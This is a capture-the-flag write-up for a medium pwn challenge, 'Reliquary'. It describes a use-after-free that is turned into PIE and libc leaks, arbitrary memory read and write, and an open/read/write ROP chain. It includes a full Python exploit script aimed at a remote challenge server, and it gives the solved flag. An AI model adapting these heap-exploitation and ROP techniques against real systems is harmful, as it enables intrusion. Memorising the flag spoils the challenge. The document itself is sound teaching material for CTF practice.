---
title: "Reliquary"
ctf: "Standalone challenge"
date: 2026-12-27
category: pwn
difficulty: medium
points: "Not provided"
flag_format: "BYPASS_CTF{...}"
---

# Reliquary

## Summary

The discard operation leaves a stale slot and links the relic buffer into a freelist. Reusing those allocations creates overlapping relic metadata, which gives arbitrary memory read/write and a stack-based ORW chain.

## Solution

1. Forge a 48-byte relic, discard it, then inspect the stale slot. Discard writes the slab-record pointer into the relic buffer. The leaked pointer is `PIE + 0x40e0`, so subtract `0x40e0` to recover the PIE base.

2. Forge a second 48-byte relic. The freelist returns the old relic buffer as metadata, then returns the old slab record as data. The second relic's bytes overwrite that stale record. Set its size to 8 and data pointer to `PIE + 0x3fb8` to leak `read@GOT`. Subtract the bundled libc's `read` offset, `0x114760`, to recover libc base.

3. Reforge slot 1 to overwrite the stale record's size and data pointer. Inspect slot 0 for arbitrary reads; reforge slot 0 for arbitrary writes. Read libc `environ` at offset `0x222200`, scan nearby stack memory for `libc + 0x29d90` (the return address from `main`), then replace it with a ROP chain.

4. The ROP chain uses allowed `open`, `read`, and `write` syscalls to read `flag.txt`. Save the solver below as `solve_reliquary.py`, then run `python3 solve_reliquary.py`. Optional arguments: `HOST PORT FLAG_PATH`.

## Solver

```python
#!/usr/bin/env python3
import socket
import struct
import sys


HOST = sys.argv[1] if len(sys.argv) > 1 else "20.207.193.56"
PORT = int(sys.argv[2]) if len(sys.argv) > 2 else 9101
FLAG_PATH = sys.argv[3] if len(sys.argv) > 3 else "flag.txt"


class Tube:
    def __init__(self, sock):
        self.sock = sock
        self.buffer = bytearray()

    def send(self, data):
        self.sock.sendall(data)

    def sendline(self, data):
        self.send(data + b"\n")

    def recv_until(self, marker):
        while True:
            pos = self.buffer.find(marker)
            if pos >= 0:
                end = pos + len(marker)
                result = bytes(self.buffer[:end])
                del self.buffer[:end]
                return result
            chunk = self.sock.recv(4096)
            if not chunk:
                raise EOFError(bytes(self.buffer))
            self.buffer.extend(chunk)

    def recv_exact(self, size):
        while len(self.buffer) < size:
            chunk = self.sock.recv(max(4096, size - len(self.buffer)))
            if not chunk:
                raise EOFError(bytes(self.buffer))
            self.buffer.extend(chunk)
            if len(self.buffer) < size and b"[1]forge" in self.buffer:
                raise RuntimeError(
                    f"remote returned {len(self.buffer)} bytes before menu: "
                    f"{bytes(self.buffer[:80])!r}"
                )
        result = bytes(self.buffer[:size])
        del self.buffer[:size]
        return result


def pack64(value):
    return struct.pack("<Q", value)


def forge(tube, payload):
    tube.sendline(b"1")
    tube.recv_until(b"length (max 48): ")
    tube.sendline(b"48")
    tube.recv_until(b"relic bytes: ")
    tube.send(payload)
    tube.recv_until(b"> ")


def inspect(tube, index, size):
    tube.sendline(b"2")
    tube.recv_until(b"which: ")
    tube.sendline(str(index).encode())
    data = tube.recv_exact(size)
    tube.recv_until(b"> ")
    return data


def set_fake_relic(tube, address, size):
    payload = pack64(0) + pack64(size) + pack64(address) + b"Z" * 24
    tube.sendline(b"3")
    tube.recv_until(b"which: ")
    tube.sendline(b"1")
    tube.recv_until(b"new bytes: ")
    tube.send(payload)
    tube.recv_until(b"> ")


def read_memory(tube, address, size):
    data = bytearray()
    while len(data) < size:
        chunk_size = min(0x400, size - len(data))
        set_fake_relic(tube, address + len(data), chunk_size)
        data.extend(inspect(tube, 0, chunk_size))
    return bytes(data)


def write_memory(tube, address, data):
    set_fake_relic(tube, address, len(data))
    tube.sendline(b"3")
    tube.recv_until(b"which: ")
    tube.sendline(b"0")
    tube.recv_until(b"new bytes: ")
    tube.send(data)
    tube.recv_until(b"> ")


def main():
    with socket.create_connection((HOST, PORT), timeout=8) as sock:
        sock.settimeout(8)
        tube = Tube(sock)
        tube.recv_until(b"> ")

        forge(tube, b"A" * 48)
        tube.sendline(b"4")
        tube.recv_until(b"which: ")
        tube.sendline(b"0")
        tube.recv_until(b"> ")

        stale_data = inspect(tube, 0, 48)
        slab_node = struct.unpack("<Q", stale_data[:8])[0]
        pie_base = slab_node - 0x40E0
        if pie_base & 0xFFF:
            raise RuntimeError(f"unexpected PIE leak: {slab_node:#x}")

        read_got = pie_base + 0x3FB8
        second_relic = pack64(0) + pack64(8) + pack64(read_got) + b"B" * 24
        forge(tube, second_relic)

        read_address = struct.unpack("<Q", inspect(tube, 0, 8))[0]
        libc_base = read_address - 0x114760
        if libc_base & 0xFFF:
            raise RuntimeError(f"unexpected libc leak: {read_address:#x}")

        environ = struct.unpack(
            "<Q", read_memory(tube, libc_base + 0x222200, 8)
        )[0]
        main_return = libc_base + 0x29D90
        matches = []
        for relative in range(-0x1000, 0x1000, 0x100):
            address = environ + relative
            try:
                stack_chunk = read_memory(tube, address, 0x100)
            except RuntimeError:
                tube.recv_until(b"> ")
                continue
            matches.extend(
                address + offset
                for offset in range(0, len(stack_chunk) - 7, 8)
                if struct.unpack_from("<Q", stack_chunk, offset)[0] == main_return
            )
        if len(matches) != 1:
            raise RuntimeError(
                f"main return scan found {len(matches)} matches; "
                f"environ={environ:#x}"
            )
        return_slot = matches[0]

        pop_rax = libc_base + 0x45E40
        pop_rdi = libc_base + 0x2A3E5
        pop_rsi = libc_base + 0x2BE51
        pop_rdx_rbx = libc_base + 0x90399
        syscall_ret = libc_base + 0x91206
        xchg_eax_edi = libc_base + 0x164E3E
        output_buffer = pie_base + 0x6000

        chain = [
            pop_rdi, 0,
            pop_rsi, 0,
            pop_rdx_rbx, 0, 0,
            pop_rax, 2,
            syscall_ret,
            xchg_eax_edi,
            pop_rsi, output_buffer,
            pop_rdx_rbx, 0x200, 0,
            pop_rax, 0,
            syscall_ret,
            pop_rdi, 1,
            pop_rsi, output_buffer,
            pop_rdx_rbx, 0x200, 0,
            pop_rax, 1,
            syscall_ret,
            pop_rdi, 0,
            pop_rax, 60,
            syscall_ret,
        ]
        path_address = return_slot + len(chain) * 8
        chain[1] = path_address
        rop = b"".join(pack64(value) for value in chain)
        rop += FLAG_PATH.encode() + b"\0"

        write_memory(tube, return_slot, rop)
        tube.sendline(b"5")

        output = bytearray()
        while True:
            try:
                chunk = sock.recv(4096)
            except socket.timeout:
                break
            if not chunk:
                break
            output.extend(chunk)

        sys.stdout.buffer.write(output.rstrip(b"\0"))


if __name__ == "__main__":
    main()
```

## Flag

```text
BYPASS_CTF{sl4b_uaf_d3r1v3d_l34ks_orw_345b817a}
```
